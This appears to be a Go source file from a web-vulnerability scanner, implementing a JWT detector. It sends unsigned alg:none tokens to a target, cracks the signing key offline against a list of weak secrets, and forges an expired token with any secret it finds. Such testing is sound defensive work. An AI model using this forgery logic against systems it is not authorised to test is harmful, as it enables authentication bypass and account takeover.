package interp

// detect6.go — authentication, session, API and business-logic detectors
// (v0.4): JWT analysis, IDOR, race conditions, CSRF, mass assignment,
// GraphQL abuse, data exposure and session fixation.

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"

	"github.com/Jahongir-Toshtemirov/frodon/internal/ast"
)

// ---------- JWT analysis ----------

var weakJWTSecrets = []string{
	"secret", "password", "changeme", "key", "jwt_secret", "abc123",
	"123456", "test", "supersecret", "your-256-bit-secret", "mysecret", "dev",
}

func b64urlDecode(s string) ([]byte, error) {
	return base64.RawURLEncoding.DecodeString(strings.TrimRight(s, "="))
}

func b64urlEncode(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

func mustJSON(v any) []byte {
	b, _ := json.Marshal(v)
	return b
}

// jwtSend sends a forged/variant token to the target path as a bearer token.
func (r *Runner) jwtSend(ctx *Ctx, s *ast.DetectStmt, token string) (int, error) {
	res, err := r.doRequest(ctx, "GET", s.Path, "", nil, map[string]string{"Authorization": "Bearer " + token})
	if err != nil || res == nil || res.Err != nil {
		return 0, err
	}
	return res.Status, nil
}

// detectJWT — alg:none bypass, weak signing secret (offline HMAC
// verification against a candidate list) and expiry enforcement.
func (r *Runner) detectJWT(ctx *Ctx, s *ast.DetectStmt, scan string) error {
	tok, err := r.interpString(s.Token, ctx)
	if err != nil {
		return err
	}
	parts := strings.Split(tok, ".")
	if len(parts) != 3 {
		r.recordVuln("warn", "candidate", scan, "jwt",
			fmt.Sprintf("detect jwt: token provided for %s is not a well-formed JWT (%d parts)", s.Path, len(parts)))
		return nil
	}
	hdrJSON, e1 := b64urlDecode(parts[0])
	plJSON, e2 := b64urlDecode(parts[1])
	if e1 != nil || e2 != nil {
		r.recordVuln("warn", "candidate", scan, "jwt", "detect jwt: token header/payload are not valid base64url")
		return nil
	}
	var header map[string]any
	if json.Unmarshal(hdrJSON, &header) != nil {
		r.recordVuln("warn", "candidate", scan, "jwt", "detect jwt: token header is not valid JSON")
		return nil
	}
	alg, _ := header["alg"].(string)

	// 1. alg:none bypass
	if alg != "none" {
		noneHdr := b64urlEncode([]byte(`{"alg":"none","typ":"JWT"}`))
		if code, _ := r.jwtSend(ctx, s, noneHdr+"."+parts[1]+"."); code >= 200 && code < 300 {
			r.recordVuln("fail", "confirmed", scan, "jwt",
				fmt.Sprintf("detect jwt: alg=none BYPASS confirmed — %s accepted a completely unsigned token (status %d)", s.Path, code))
			return nil
		}
	}

	// 2. weak signing secret (offline HMAC verification)
	if alg == "HS256" || alg == "HS384" || alg == "HS512" {
		sig, err2 := b64urlDecode(parts[2])
		if err2 == nil {
			for _, secret := range weakJWTSecrets {
				mac := hmac.New(sha256.New, []byte(secret))
				mac.Write([]byte(parts[0] + "." + parts[1]))
				if hmac.Equal(mac.Sum(nil), sig) {
					r.recordVuln("fail", "confirmed", scan, "jwt",
						fmt.Sprintf("detect jwt: WEAK signing secret confirmed — token on %s is signed with the guessable secret %q (verified offline via HMAC)", s.Path, secret))
					// forge an EXPIRED token with the found secret
					var claims map[string]any
					if json.Unmarshal(plJSON, &claims) == nil {
						if _, hasExp := claims["exp"]; hasExp {
							claims["exp"] = 1000000000 // 2001 — long expired
							forged := parts[0] + "." + b64urlEncode(mustJSON(claims))
							mac2 := hmac.New(sha256.New, []byte(secret))
							mac2.Write([]byte(forged))
							forged += "." + b64urlEncode(mac2.Sum(nil))
							if code, _ := r.jwtSend(ctx, s, forged); code >= 200 && code < 300 {
								r.recordVuln("fail", "confirmed", scan, "jwt",
									fmt.Sprintf("detect jwt: EXPIRY NOT ENFORCED — %s accepted a token with exp=2001 signed with the weak secret (status %d)", s.Path, code))
							}
						}
					}
					return nil
				}
			}
		}
	}
	r.recordVuln("info", "confirmed", scan, "jwt",
		fmt.Sprintf("detect jwt: token for %s uses alg=%q; no alg:none bypass, no weak secret among %d candidates — structure looks sound", s.Path, alg, len(weakJWTSecrets)))
	return nil
}
